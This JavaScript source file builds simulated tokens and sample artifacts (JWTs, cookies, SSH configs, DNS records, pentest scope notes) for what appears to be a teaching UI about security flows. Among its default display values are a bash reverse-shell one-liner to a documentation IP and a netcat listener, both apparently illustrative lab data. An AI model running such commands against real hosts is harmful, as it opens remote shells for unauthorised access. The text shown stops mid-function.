/* Simulated tokens.
   Nothing here is cryptographically valid — the tokens exist so the UI can show
   *what a real token contains* and where it lives during a flow. */

export const now = () => Math.floor(Date.now() / 1000);

const SIG_ALPHABET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';

/** Deterministic pseudo-random string (same seed → same output). */
export function pseudo(seed, len) {
  let h = 2166136261 >>> 0;
  for (let i = 0; i < seed.length; i++) {
    h ^= seed.charCodeAt(i);
    h = Math.imul(h, 16777619) >>> 0;
  }
  let out = '';
  for (let i = 0; i < len; i++) {
    h ^= h << 13; h >>>= 0;
    h ^= h >>> 17;
    h ^= h << 5; h >>>= 0;
    out += SIG_ALPHABET[h % SIG_ALPHABET.length];
  }
  return out;
}

export function b64url(input) {
  const bytes = new TextEncoder().encode(String(input));
  let bin = '';
  for (const b of bytes) bin += String.fromCharCode(b);
  return btoa(bin).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}

function fromB64url(str) {
  const pad = str.length % 4 === 0 ? '' : '='.repeat(4 - (str.length % 4));
  const bin = atob(str.replace(/-/g, '+').replace(/_/g, '/') + pad);
  const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
  return new TextDecoder().decode(bytes);
}

export function decodeJwt(token) {
  if (typeof token !== 'string') return null;
  const parts = token.split('.');
  if (parts.length < 2) return null;
  try {
    return {
      header: JSON.parse(fromB64url(parts[0])),
      payload: JSON.parse(fromB64url(parts[1])),
      signature: parts[2] || '',
      parts,
    };
  } catch {
    return null;
  }
}

/** Build a fake but structurally valid JWT. */
export function mockJwt(payload, header = { alg: 'RS256', typ: 'JWT', kid: 'og-sig-2026-07' }, seed = 'onegate') {
  return `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(payload))}.${pseudo(seed + JSON.stringify(payload).slice(0, 40), 342)}`;
}

export const KINDS = {
  jwt:    { label: 'Access token (JWT)',      chip: 'AT·jwt',   cls: 'k-jwt' },
  opaque: { label: 'Access token (opaque)',   chip: 'AT·opaque', cls: 'k-opaque' },
  id:     { label: 'ID token',                chip: 'id_token', cls: 'k-id' },
  rt:     { label: 'Refresh token',           chip: 'RT',       cls: 'k-rt' },
  code:   { label: 'Authorization code',      chip: 'code',     cls: 'k-code' },
  cookie: { label: 'Cookie',                  chip: 'cookie',   cls: 'k-cookie' },
  session:{ label: 'Server-side session',     chip: 'session',  cls: 'k-session' },
  csrf:   { label: 'CSRF token',              chip: 'csrf',     cls: 'k-csrf' },
  saml:   { label: 'SAML assertion',          chip: 'SAML',     cls: 'k-saml' },
  claims: { label: 'Claims / identity',       chip: 'claims',   cls: 'k-claims' },
  jwk:    { label: 'Public key (JWKS)',       chip: 'JWK',      cls: 'k-jwk' },
  statement: { label: 'Federation entity statement', chip: 'entity', cls: 'k-statement' },
  secret: { label: 'Client secret',           chip: 'secret',   cls: 'k-rt' },
  image:  { label: 'Container image',          chip: 'image',    cls: 'k-image' },
  container: { label: 'Container',             chip: 'container', cls: 'k-container' },
  volume: { label: 'Volume',                   chip: 'volume',   cls: 'k-volume' },
  compose: { label: 'Compose configuration',   chip: 'compose',  cls: 'k-config' },
  dockerfile: { label: 'Dockerfile',           chip: 'Dockerfile', cls: 'k-config' },
  layer:  { label: 'Image layer',              chip: 'layer',    cls: 'k-layer' },
  commit: { label: 'Git commit',               chip: 'commit',   cls: 'k-git' },
  branch: { label: 'Git branch',               chip: 'branch',   cls: 'k-git' },
  tag:    { label: 'Git tag',                  chip: 'tag',      cls: 'k-tag' },
  workflow: { label: 'GitHub Actions workflow', chip: 'workflow', cls: 'k-workflow' },
  network: { label: 'Container network',         chip: 'network',  cls: 'k-network' },
  file:   { label: 'Project file',               chip: 'file',     cls: 'k-config' },
  request: { label: 'HTTP request',              chip: 'request',  cls: 'k-request' },
  response: { label: 'HTTP response',            chip: 'response', cls: 'k-response' },
  certificate: { label: 'TLS certificate',       chip: 'cert',     cls: 'k-cert' },
  acl:    { label: 'HAProxy ACL',                chip: 'ACL',      cls: 'k-acl' },
  backend: { label: 'HAProxy backend',           chip: 'backend',  cls: 'k-backend' },
  server: { label: 'Backend server',             chip: 'server',   cls: 'k-server' },
  metric: { label: 'HAProxy metric',             chip: 'metric',   cls: 'k-metric' },
  log:    { label: 'HAProxy log line',           chip: 'log',      cls: 'k-log' },
  capture: { label: 'esxtop capture',             chip: 'CSV',      cls: 'k-capture' },
  rc:     { label: 'esxtop rc file',              chip: 'rc',       cls: 'k-config' },
  stat:   { label: 'Counter series',              chip: 'stat',     cls: 'k-stat' },
  finding: { label: 'Analysis finding',           chip: 'finding',  cls: 'k-finding' },
  report: { label: 'Capture report',              chip: 'report',   cls: 'k-report' },
  vm:     { label: 'Virtual machine',             chip: 'VM',       cls: 'k-vm' },
  lun:    { label: 'Datastore / LUN',              chip: 'LUN',      cls: 'k-lun' },
  host:   { label: 'ESXi host',                   chip: 'host',     cls: 'k-host' },
  dnsquery: { label: 'DNS query',                 chip: 'query',    cls: 'k-request' },
  dnsanswer: { label: 'DNS answer',               chip: 'answer',   cls: 'k-response' },
  bindconf: { label: 'BIND configuration',        chip: 'named.conf', cls: 'k-config' },
  zone:   { label: 'Zone file',                   chip: 'zone',     cls: 'k-config' },
  record: { label: 'DNS record',                  chip: 'RR',       cls: 'k-claims' },
  rrset:  { label: 'Resource record set',         chip: 'RRset',    cls: 'k-capture' },
  dnskey: { label: 'DNSSEC key',                  chip: 'DNSKEY',   cls: 'k-jwk' },
  ds:     { label: 'Delegation signer',           chip: 'DS',       cls: 'k-jwk' },
  rrsig:  { label: 'DNSSEC signature',            chip: 'RRSIG',    cls: 'k-jwt' },
  nsec:   { label: 'Denial of existence',         chip: 'NSEC3',    cls: 'k-tag' },
  tsig:   { label: 'TSIG key',                    chip: 'TSIG',     cls: 'k-rt' },
  journal: { label: 'Zone journal',               chip: 'journal',  cls: 'k-log' },
  cache:  { label: 'Resolver cache',              chip: 'cache',    cls: 'k-session' },
  dnsacl: { label: 'BIND ACL',                    chip: 'ACL',      cls: 'k-acl' },
  bindpolicy: { label: 'DNSSEC policy',           chip: 'policy',   cls: 'k-config' },
  dnserror: { label: 'DNS error',                 chip: 'SERVFAIL', cls: 'k-finding' },
  fingerprint: { label: 'Key fingerprint',        chip: 'SHA256',   cls: 'k-claims' },
  sshkey: { label: 'SSH key',                     chip: 'key',      cls: 'k-jwk' },
  sshconfig: { label: 'ssh_config',               chip: 'ssh_config', cls: 'k-config' },
  sshdconfig: { label: 'sshd_config',             chip: 'sshd_config', cls: 'k-config' },
  knownhosts: { label: 'known_hosts',             chip: 'known_hosts', cls: 'k-config' },
  authorizedkeys: { label: 'authorized_keys',     chip: 'authorized_keys', cls: 'k-config' },
  sshsession: { label: 'SSH session',             chip: 'session',  cls: 'k-session' },
  sshcerta: { label: 'SSH certificate',           chip: 'cert',     cls: 'k-cert' },
  forward: { label: 'Port forward',               chip: 'forward',  cls: 'k-network' },
  payload: { label: 'Payload',                    chip: 'payload',  cls: 'k-workflow' },
  listener: { label: 'Listener',                  chip: 'listener', cls: 'k-server' },
  shell: { label: 'Shell session',                chip: 'shell',    cls: 'k-container' },
  pty: { label: 'PTY state',                      chip: 'PTY',      cls: 'k-session' },
  fd: { label: 'File descriptors',                chip: 'fd 0/1/2', cls: 'k-config' },
  process: { label: 'Process',                    chip: 'pid',      cls: 'k-vm' },
  netconn: { label: 'Network connection',         chip: 'socket',   cls: 'k-request' },
  firewall: { label: 'Firewall / NAT rule',       chip: 'firewall', cls: 'k-acl' },
  evidence: { label: 'Evidence',                  chip: 'evidence', cls: 'k-finding' },
  scope: { label: 'Scope / rules of engagement',  chip: 'scope',    cls: 'k-config' },
  checklist: { label: 'Methodology checklist',     chip: 'checklist', cls: 'k-config' },
  attackpath: { label: 'Attack path',              chip: 'path',     cls: 'k-vm' },
  credential: { label: 'Credential material',      chip: 'cred',     cls: 'k-rt' },
  hash: { label: 'Hash / ticket',                  chip: 'hash',     cls: 'k-rt' },
  cvss: { label: 'CVSS finding',                   chip: 'CVSS',     cls: 'k-finding' },
  tenant: { label: 'Cloud tenant',                 chip: 'tenant',   cls: 'k-claims' },
  role: { label: 'Cloud role / permission',        chip: 'role',     cls: 'k-acl' },
  api: { label: 'API endpoint / schema',           chip: 'API',      cls: 'k-request' },
  graphql: { label: 'GraphQL schema / operation',  chip: 'GraphQL',  cls: 'k-config' },
  pentestreport: { label: 'Pentest report',        chip: 'report',   cls: 'k-report' },
  privatekey: { label: 'Private key',              chip: 'private',  cls: 'k-rt' },
  publickey: { label: 'Public key',                chip: 'public',   cls: 'k-jwk' },
  csr: { label: 'Certificate signing request',     chip: 'CSR',      cls: 'k-config' },
  x509: { label: 'X.509 certificate',              chip: 'X.509',    cls: 'k-cert' },
  chain: { label: 'Certificate chain',             chip: 'chain',    cls: 'k-layers' },
  tlshello: { label: 'TLS ClientHello',            chip: 'ClientHello', cls: 'k-request' },
  tlssession: { label: 'TLS session',              chip: 'TLS',      cls: 'k-session' },
  kem: { label: 'KEM / key exchange',              chip: 'KEM',      cls: 'k-network' },
  pqsig: { label: 'Post-quantum signature',        chip: 'ML-DSA',   cls: 'k-jwt' },
  hsm: { label: 'HSM / secure store',              chip: 'HSM',      cls: 'k-database' },
  cryptopolicy: { label: 'Cryptographic policy',   chip: 'policy',   cls: 'k-config' },
  ctlog: { label: 'Certificate Transparency log',  chip: 'CT',       cls: 'k-log' },
  ocsp: { label: 'OCSP / CRL status',              chip: 'revocation', cls: 'k-finding' },
  ipv4addr: { label: 'IPv4 address / prefix',      chip: 'IPv4',     cls: 'k-host' },
  ipv6addr: { label: 'IPv6 address / prefix',      chip: 'IPv6',     cls: 'k-host' },
  packet: { label: 'Packet / frame',               chip: 'packet',   cls: 'k-request' },
  route: { label: 'Route / FIB entry',             chip: 'route',    cls: 'k-workflow' },
  arp: { label: 'ARP / neighbour entry',           chip: 'ARP',      cls: 'k-network' },
  natrule: { label: 'NAT rule',                    chip: 'NAT',      cls: 'k-acl' },
  conntrack: { label: 'Conntrack flow',            chip: 'flow',     cls: 'k-session' },
  subnet: { label: 'Subnet allocation',            chip: 'subnet',   cls: 'k-layers' },
  nd: { label: 'Neighbor discovery state',         chip: 'ND',       cls: 'k-network' },
  ra: { label: 'Router advertisement',             chip: 'RA',       cls: 'k-network' },
  dnsrecord: { label: 'DNS A/AAAA record',         chip: 'DNS',      cls: 'k-jwk' },
};

export const STORES = {
  browser:  { label: 'Browser / user agent', hint: 'anything here is reachable by JavaScript or the user' },
  onegate:  { label: 'OneGate session store', hint: 'server-side: sessions, codes, tokens, attribute cache' },
  frontend: { label: 'Frontend / web server', hint: 'server-side session of the web tier' },
  backend:  { label: 'Backend / API',        hint: 'validated claims only — usually no raw token is kept' },
  idp:      { label: 'Partner IdP / trust anchor', hint: 'external OP, SAML IdP, or OpenID Federation trust anchor' },
  sp:       { label: 'Partner SP / app',     hint: 'the external service provider' },
  attr:     { label: 'Attribute source',     hint: 'the user attribute / entitlement service' },
  local:    { label: 'Local machine',        hint: 'working tree, CLI context, shell environment and local files' },
  docker:   { label: 'Docker Engine',        hint: 'images, layers, build cache and daemon state' },
  container:{ label: 'Running container',    hint: 'the isolated process, its filesystem and environment' },
  volume:   { label: 'Docker volume',         hint: 'persistent data managed by Docker' },
  network:  { label: 'Container network',     hint: 'bridge or user-defined network' },
  gitrepo:  { label: 'Git repository',       hint: 'index, commits, refs and reflog' },
  gitremote:{ label: 'Git remote',           hint: 'origin and upstream refs on GitHub' },
  reflog:   { label: 'Reflog & backups',     hint: 'local recovery refs, patches and stashes' },
  github:   { label: 'GitHub / Actions',     hint: 'repository metadata, workflow runs and package access' },
  registry: { label: 'Container registry',   hint: 'GHCR tags, digests and package visibility' },
  deployment: { label: 'Deployment host',    hint: 'the machine or platform that pulls and runs the image' },
  haproxy:  { label: 'HAProxy',              hint: 'frontends, backends, ACLs, TLS and runtime state' },
  servers:  { label: 'Backend servers',      hint: 'upstream app servers and health state' },
  logs:     { label: 'Logs & events',        hint: 'request logs, metric events and errors' },
  certs:    { label: 'TLS certificates',     hint: 'certificate files, chains and trust' },
  esxi:     { label: 'ESXi host',            hint: 'VMkernel, pCPUs, memory and storage/network stack' },
  esxtop:   { label: 'esxtop',              hint: 'interactive panels, batch process and replay' },
  capture:  { label: 'Capture / session',    hint: 'PDH-CSV, gzip, parser session and report' },
  vmguest:  { label: 'Virtual machine',      hint: 'guest workload, vCPUs, memory and virtual disk' },
  datastore:{ label: 'Datastore / array',    hint: 'VMFS/NFS datastore, LUN, path and array' },
  vswitch:  { label: 'Virtual switch',       hint: 'vSwitch/DVS port, uplink and teaming' },
  physical: { label: 'Physical network',     hint: 'physical switch, NIC and link' },
  dnsclient:{ label: 'Client / stub resolver', hint: 'a browser, dig, DHCP client or stub resolver' },
  home:     { label: 'Home network',         hint: 'laptops, phones, IoT and the router DNS path' },
  router:   { label: 'Home router',          hint: 'DHCP, DNS forwarder, upstream resolver and NAT' },
  resolver: { label: 'Recursive resolver',   hint: 'BIND resolver: recursion, cache and DNSSEC validation' },
  internet: { label: 'Root & TLD',           hint: 'root hints, root zone, TLD delegation and trust anchor' },
  parent:   { label: 'Parent zone / registry', hint: 'parent NS delegation, glue and DS records' },
  authority:{ label: 'Authoritative server', hint: 'named, zone data and authoritative answers' },
  zonedata: { label: 'Zone data',            hint: 'master files, RRsets, serial and journals' },
  dnssec:   { label: 'DNSSEC keys & trust',  hint: 'DNSKEY, DS, RRSIG, NSEC3 and trust anchors' },
  transfer: { label: 'Transfers & updates',  hint: 'NOTIFY, AXFR/IXFR, TSIG, journal and dynamic updates' },
  dnslogs:  { label: 'DNS logs & metrics',   hint: 'query, security, xfer, dnssec and update channels' },
  ca:       { label: 'SSH CA / trust',       hint: 'signing keys, principals, validity and revocation' },
  agent:    { label: 'ssh-agent',            hint: 'loaded private keys and the agent socket' },
  sshnet:   { label: 'SSH transport',        hint: 'TCP 22, version exchange, KEX and encrypted packets' },
  bastion:  { label: 'Jump host',            hint: 'ProxyJump endpoint, sshd policy and audit' },
  sshd:     { label: 'SSH server',           hint: 'sshd_config, host keys, authorized keys and sessions' },
  sshaudit: { label: 'SSH logs & audit',     hint: 'auth.log, journald, failed logins and session records' },
  target:   { label: 'Target host',          hint: 'service, shell process, file descriptors and TTY' },
  operator: { label: 'Operator workstation', hint: 'listener, notes, capture and authorization' },
  relay:    { label: 'Relay / public host',  hint: 'internet-facing listener or SSH remote forward' },
  egress:   { label: 'NAT & firewall',       hint: 'outbound path, inbound policy and address translation' },
  defender: { label: 'Defender / telemetry', hint: 'EDR, auditd, process tree and network flow evidence' },
  evidence: { label: 'Evidence & logs',      hint: 'timeline, packet capture, audit records and notes' },
  shellsession: { label: 'Shell & PTY state', hint: 'shell process, descriptors, terminal mode and job control' },
  engagement: { label: 'Engagement workbench', hint: 'scope, rules of engagement, checklist and notes' },
  recon: { label: 'Recon & OSINT',            hint: 'DNS, certificates, ASN, code and public data' },
  edge: { label: 'Edge & gateway',            hint: 'WAF, CDN, proxy and API gateway' },
  estate: { label: 'Target estate',           hint: 'the web, API, identity, AD and cloud surface' },
  app: { label: 'Web application',            hint: 'requests, responses, sessions and source' },
  api: { label: 'API / GraphQL',              hint: 'endpoints, schemas, tokens and business logic' },
  identity: { label: 'Identity provider',     hint: 'OAuth, OIDC, JWT, tenants and roles' },
  ad: { label: 'Active Directory',            hint: 'domains, Kerberos, NTLM, ACLs and ADCS' },
  cloud: { label: 'Cloud tenant',             hint: 'Entra ID, Microsoft 365, Azure and Graph' },
  soc: { label: 'SOC & detection',            hint: 'EDR, SIEM, audit logs and response' },
  creds: { label: 'Credentials & tickets',    hint: 'hashes, tickets, tokens and secrets collected' },
  deliverable: { label: 'Findings & report',  hint: 'evidence, CVSS, remediation and retest plan' },
  keylab: { label: 'Key lab / offline',        hint: 'generation, CSR, backup and destruction' },
  pki: { label: 'PKI / CA',                    hint: 'roots, intermediates, templates and issuance' },
  trust: { label: 'Trust store',               hint: 'root CAs, known_hosts and pinned keys' },
  endpoint: { label: 'TLS / SSH endpoint',     hint: 'protocol policy, key exchange and certificates' },
  tls: { label: 'TLS session',                 hint: 'handshake, record keys and negotiated algorithms' },
  sshkeys: { label: 'SSH keys & agent',        hint: 'private/public keys, agent and certificates' },
  scanner: { label: 'Scanner & inventory',     hint: 'key-scanner, expiry, grades and findings' },
  monitor: { label: 'Logs & alerts',           hint: 'CT, OCSP, handshake and configuration drift' },
  hsm: { label: 'HSM / secure store',           hint: 'non-exportable keys, PKCS#11 and attestation' },
  cryptopolicy: { label: 'Crypto policy',       hint: 'TLS/SSH versions, algorithms and PQC groups' },
  netlab: { label: 'Network lab',               hint: 'address plan, commands and calculator' },
  lan: { label: 'LAN segment',                  hint: 'client subnet, gateway, on-link state' },
  wan: { label: 'WAN / public edge',            hint: 'public addresses, upstream and return path' },
  nat: { label: 'NAT policy & state',           hint: 'SNAT, DNAT, PAT and translations' },
  conntrack: { label: 'Conntrack table',        hint: 'five-tuple flows, states and timeouts' },
  subnets: { label: 'Subnet plan / IPAM',       hint: 'prefixes, allocations and growth reserve' },
  nd: { label: 'Neighbor / NDP state',          hint: 'ARP and IPv6 neighbor cache' },
  routes: { label: 'Routing table',             hint: 'FIB, next hops and preferences' },
  firewall: { label: 'Firewall policy',         hint: 'ICMP, extension headers and first-hop security' },
  dns: { label: 'DNS records',                  hint: 'A, AAAA, PTR and split horizon' },
};

/** Turn a scenario token definition into a concrete, displayable token. */
export function materialize(item, ctx = {}) {
  const t = ctx.now ?? now();
  const iss = ctx.iss || 'https://login.example.com/mg-local/portal';
  const aud = ctx.aud || 'api.orders';
  const sub = ctx.sub || 'a1b2c3d4-7f31-4a1e-9d2c-55e0f1a2b3c4';
  const clientId = ctx.clientId || 'portal-spa';
  const scope = ctx.scope || 'openid profile orders.read';
  const sid = ctx.sid || pseudo('sid' + sub, 24);
  const seed = `${ctx.scenarioId || 'og'}:${item.id}:${item.kind}`;
  const out = { ...item, kind: item.kind || 'opaque' };

  if (item.value) return out; // explicit value (e.g. SAML XML, plain text)

  switch (out.kind) {
    case 'jwt':
      out.value = mockJwt({
        iss, sub, aud,
        client_id: clientId,
        scope,
        exp: t + (item.ttl ?? 900),
        iat: t,
        jti: pseudo(seed + 'jti', 22),
        typ: 'at+jwt',
        ...(item.claims || {}),
      }, { alg: 'RS256', typ: 'at+jwt', kid: 'og-sig-2026-07' }, seed);
      break;
    case 'id':
      out.value = mockJwt({
        iss, sub, aud: clientId,
        exp: t + (item.ttl ?? 900),
        iat: t,
        auth_time: t - 12,
        nonce: pseudo(seed + 'nonce', 22),
        sid,
        preferred_username: 'roger.lind',
        name: 'Roger Lind',
        given_name: 'Roger',
        family_name: 'Lind',
        email: 'roger.lind@example.com',
        email_verified: true,
        ...(item.claims || {}),
      }, { alg: 'RS256', typ: 'JWT', kid: 'og-sig-2026-07' }, seed);
      break;
    case 'opaque':
      out.value = 'at_' + pseudo(seed, 43);
      break;
    case 'rt':
      out.value = 'rt_' + pseudo(seed, 48);
      break;
    case 'code':
      out.value = 'ac_' + pseudo(seed, 32);
      break;
    case 'cookie': {
      const cookieName = out.cookieName || out.claims?.name || 'ONEGATE_BFF';
      out.value = `${cookieName}=${pseudo(seed, 64)}`;
      break;
    }
    case 'session':
      out.value = 'sess_' + pseudo(seed, 40);
      break;
    case 'csrf':
      out.value = pseudo(seed, 32);
      break;
    case 'secret':
      out.value = 'cs_' + pseudo(seed, 40);
      break;
    case 'jwk':
      out.value = JSON.stringify({
        keys: [
          {
            kty: 'RSA', use: 'sig', kid: 'og-sig-2026-07', alg: 'RS256',
            n: pseudo(seed + 'n', 96) + '...', e: 'AQAB',
            x5t: pseudo(seed + 'x5t', 27),
          },
        ],
      }, null, 2);
      break;
    case 'statement':
      out.value = mockJwt({
        iss: ctx.iss || 'https://op.example.com',
        sub: ctx.iss || 'https://op.example.com',
        iat: t,
        exp: t + (item.ttl ?? 3600),
        jwks: { keys: [{ kty: 'RSA', use: 'sig', kid: 'fed-key-1', alg: 'RS256', n: pseudo(seed + 'fedn', 96) + '...', e: 'AQAB' }] },
        ...(item.claims || {}),
      }, { alg: 'RS256', typ: 'entity-statement+jwt', kid: out.headerKid || 'fed-key-1' }, seed);
      break;
    case 'claims':
      out.value = JSON.stringify(item.claims || { sub, name: 'Roger Lind', scope }, null, 2);
      break;
    case 'image':
      out.value = `sha256:${pseudo(seed, 64)}`;
      break;
    case 'container':
      out.value = `ctr_${pseudo(seed, 32)}`;
      break;
    case 'volume':
      out.value = `vol_${pseudo(seed, 32)}`;
      break;
    case 'layer':
      out.value = `sha256:${pseudo(seed, 64)}`;
      break;
    case 'compose':
      out.value = item.value || 'services:\n  app:\n    image: example/app:latest\n';
      break;
    case 'dockerfile':
      out.value = item.value || 'FROM alpine:3.20\nCMD ["sh"]\n';
      break;
    case 'commit':
      out.value = pseudo(seed, 40);
      break;
    case 'branch':
      out.value = item.branch || 'main';
      break;
    case 'tag':
      out.value = item.tag || 'v1.2.0';
      break;
    case 'workflow':
      out.value = item.value || 'name: Build and publish GHCR image\non: [push]\n';
      break;
    case 'network':
      out.value = item.value || 'bridge';
      break;
    case 'file':
      out.value = item.value || '.env\n.env.*\n!.env.example\n';
      break;
    case 'request':
      out.value = item.value || 'GET / HTTP/1.1\nHost: example.com\nUser-Agent: browser\n';
      break;
    case 'response':
      out.value = item.value || 'HTTP/1.1 200 OK\nContent-Type: text/html\n';
      break;
    case 'certificate':
      out.value = item.value || 'CN=example.com · Let\'s Encrypt / internal CA · chain + key reference';
      break;
    case 'acl':
      out.value = item.value || 'acl is_api path_beg /api';
      break;
    case 'backend':
      out.value = item.value || 'backend app_servers\n  balance roundrobin\n  server web1 10.0.0.11:8080 check';
      break;
    case 'server':
      out.value = item.value || 'web1 10.0.0.11:8080 check';
      break;
    case 'metric':
      out.value = item.value || 'requests/sec · errors · queue · response time';
      break;
    case 'log':
      out.value = item.value || 'client:port [date] frontend backend/server status timers';
      break;
    case 'capture':
      out.value = item.value || '"(PDH-CSV 4.0) (UTC)(0)","\\\\esxi01\\Group Cpu(...)\\% Used",…\n"11/03/2026 09:00:00","12.4",…';
      break;
    case 'rc':
      out.value = item.value || 'abcdefghij\nabcdefghijklmnopq\nABCDEfGHIJkl\nABcdeFGhIJKLmnop\naBCDEfghIJKl\nabcdefghijklmnopq\nabcdef\nabcdef\nAbcDEFGHijKlmN\nABCdEf\n5p\n';
      break;
    case 'stat':
      out.value = item.value || 'P95 13.4% · P05 2.1% · max 19.8%\nseries: Vcpu(WEB-01:...:vmx-vcpu-0)\\% Ready';
      break;
    case 'finding':
      out.value = item.value || 'CRITICAL · vCPU ready time is elevated\nentity: WEB-01 · metric: %RDY\nP95 13.4% vs guardrail 10%';
      break;
    case 'report':
      out.value = item.value || 'ESXtop Lens capture report\nexecutive summary · action plan · findings · technical reference';
      break;
    case 'vm':
      out.value = item.value || 'VM: WEB-01 · 4 vCPU · 16 GB\nworlds: vmx, vcpu0-3, mks';
      break;
    case 'lun':
      out.value = item.value || 'naa.6001405a… · VMFS datastore\nDAVG 16.6 ms · KAVG 2.1 ms · GAVG 18.7 ms';
      break;
    case 'host':
      out.value = item.value || 'esxi01 · 2 sockets · 24 pCPUs · 512 GB\nVMkernel · vSwitch · vSCSI · NMP';
      break;
    case 'fingerprint':
      out.value = item.value || `SHA256:${pseudo(seed, 43)} lab@example.com (ED25519)`;
      break;
    case 'sshkey':
      out.value = item.value || `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI${pseudo(seed, 32)} lab@example.com`;
      break;
    case 'sshconfig':
      out.value = item.value || 'Host lab-db\n  HostName db.example.com\n  User deploy\n  IdentityFile ~/.ssh/id_ed25519_lab\n  IdentitiesOnly yes\n';
      break;
    case 'sshdconfig':
      out.value = item.value || 'PermitRootLogin no\nPasswordAuthentication no\nKbdInteractiveAuthentication no\nAllowTcpForwarding no\n';
      break;
    case 'knownhosts':
      out.value = item.value || '[ssh.example.com]:22 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI...\n# SHA256:... (hashed host entry)';
      break;
    case 'authorizedkeys':
      out.value = item.value || 'restrict,command="/usr/local/bin/backup" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... backup@example.com';
      break;
    case 'sshsession':
      out.value = item.value || 'SSH-2.0-OpenSSH_9.8\nsession channel 0 · pty-req · shell\nclient 198.51.100.23:51544';
      break;
    case 'sshcerta':
      out.value = item.value || 'ssh-ed25519-cert-v01@openssh.com AAAAIHNzaC1lZDI1...\nprincipals="deploy" valid: 2026-12-03T08:00Z..2026-12-03T09:00Z';
      break;
    case 'forward':
      out.value = item.value || '127.0.0.1:5433 → db.internal:5432\nssh channel 2 · direct-tcpip · open';
      break;
    case 'payload':
      out.value = item.value || 'bash -i >& /dev/tcp/198.51.100.20/4443 0>&1';
      break;
    case 'listener':
      out.value = item.value || 'nc -lvnp 4443\nlistening on 0.0.0.0:4443 (lab only)';
      break;
    case 'shell':
      out.value = item.value || 'uid=1000(svc) gid=1000(svc) groups=1000(svc)\n/bin/bash · pid 4211 · ppid 4102';
      break;
    case 'pty':
      out.value = item.value || 'TERM=xterm-256color · rows=40 · cols=120\nforeground pgid 4211 · echo off · raw mode';
      break;
    case 'fd':
      out.value = item.value || '0 -> socket:[40211]\n1 -> socket:[40211]\n2 -> socket:[40211]\n3 -> /dev/pts/0';
      break;
    case 'process':
      out.value = item.value || 'pid 4211 · ppid 4102 · user www-data\n/bin/bash -i';
      break;
    case 'netconn':
      out.value = item.value || '198.51.100.23:51544 -> 203.0.113.10:4443 ESTABLISHED\nproto tcp · bytes_out 18432 · bytes_in 2201';
      break;
    case 'firewall':
      out.value = item.value || 'allow tcp/443,8443 outbound\nallow tcp/4443 outbound (lab exception)\ndeny inbound new sessions';
      break;
    case 'evidence':
      out.value = item.value || '2026-12-03T09:14:02Z auditd EXECVE pid=4211 ppid=4102\n2026-12-03T09:14:03Z netflow 198.51.100.23:51544 -> 203.0.113.10:4443';
      break;
    case 'scope':
      out.value = item.value || 'Customer: Example AB\nIn scope: app.example.com, api.example.com\nOut of scope: *.thirdparty.example, production data\nWindow: 2026-12-08 08:00-17:00 CET\nStop: destructive test or real breach -> call incident lead';
      break;
    case 'checklist':
      out.value = item.value || 'scope-rules: done\nrecon-dns: in progress\nweb-authz-matrix: todo\nreport-evidence: todo';
      break;
    case 'attackpath':
      out.value = item.value || 'web worker -> credential -> local admin -> ADCS -> domain admin\nedges: 4 · confidence: medium · evidence: 2';
      break;
    case 'credential':
      out.value = item.value || 'test-user-02 · password from approved vault\nscope: app.example.com only · expires: end of test';
      break;
    case 'hash':
      out.value = item.value || 'NTLM: 8846f7eaee8fb117ad06bdd830b7586c\nsource: lab SAM · scope: isolated host · do not reuse';
      break;
    case 'cvss':
      out.value = item.value || 'CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N\nseverity: 8.7 High · finding: broken object-level authorization';
      break;
    case 'tenant':
      out.value = item.value || 'tenant: example.onmicrosoft.com\ntenant ID: 00000000-0000-0000-0000-000000000000\nverified domains: example.com, example.se';
      break;
    case 'role':
      out.value = item.value || 'Application Administrator\nscope: tenant · assignment: PIM eligible\nrisk: can add credentials to app registrations';
      break;
    case 'api':
      out.value = item.value || 'GET /v2/orders/{id}\nauth: bearer · roles: customer, support\nschema: OpenAPI 3.1 · spec in scope';
      break;
    case 'graphql':
      out.value = item.value || 'type Query { order(id: ID!): Order }\ntype Order { id: ID! total: Int owner: User }\nintrospection: enabled in lab';
      break;
    case 'pentestreport':
      out.value = item.value || 'Pentest report — Example AB\nscope · methodology · findings · evidence · remediation · retest';
      break;
    case 'privatekey':
      out.value = item.value || '[private key material omitted — never displayed or copied]';
      break;
    case 'publickey':
      out.value = item.value || 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... lab@example.com';
      break;
    case 'csr':
      out.value = item.value || '-----BEGIN CERTIFICATE REQUEST-----\n...CSR bytes...\n-----END CERTIFICATE REQUEST-----';
      break;
    case 'x509':
      out.value = item.value || 'X.509 leaf: CN=app.example.com\nSAN=DNS:app.example.com\nissuer=Example Intermediate CA\nvalid 90 days';
      break;
    case 'chain':
      out.value = item.value || 'leaf -> Example Intermediate CA -> Example Root CA\npath length 1 · key usage · EKU serverAuth';
      break;
    case 'tlshello':
      out.value = item.value || 'TLS 1.3 ClientHello\nSNI=app.example.com · ALPN=h2,http/1.1\ngroups=X25519MLKEM768,X25519,P-256';
      break;
    case 'tlssession':
      out.value = item.value || 'TLS 1.3 · TLS_AES_256_GCM_SHA384\nkey exchange=X25519MLKEM768\ncertificate signature=ECDSA P-256';
      break;
    case 'kem':
      out.value = item.value || 'hybrid KEM: X25519 + ML-KEM-768\nshared secret -> HKDF -> traffic keys';
      break;
    case 'pqsig':
      out.value = item.value || 'ML-DSA-65 signature (simulated)\npublic key 1952 bytes · signature 3309 bytes';
      break;
    case 'hsm':
      out.value = item.value || 'PKCS#11 token: lab-hsm\nkey: non-exportable · sign only\nmechanism: CKM_ECDSA';
      break;
    case 'cryptopolicy':
      out.value = item.value || 'TLS 1.3 + TLS 1.2\nhybrid groups first\nno TLS 1.0/1.1 · no RSA key exchange';
      break;
    case 'ctlog':
      out.value = item.value || 'CT log: example-ct-2026\nSCT count 2 · leaf included\nmonitor for unexpected issuance';
      break;
    case 'ocsp':
      out.value = item.value || 'OCSP: good\nCRL: not revoked\nKRL: serial 4211 not listed';
      break;
    case 'cache':
      out.value = item.value || 'RRset cache entry\nqname · qtype · TTL remaining\nsource: authoritative answer';
      break;
    case 'ipv4addr':
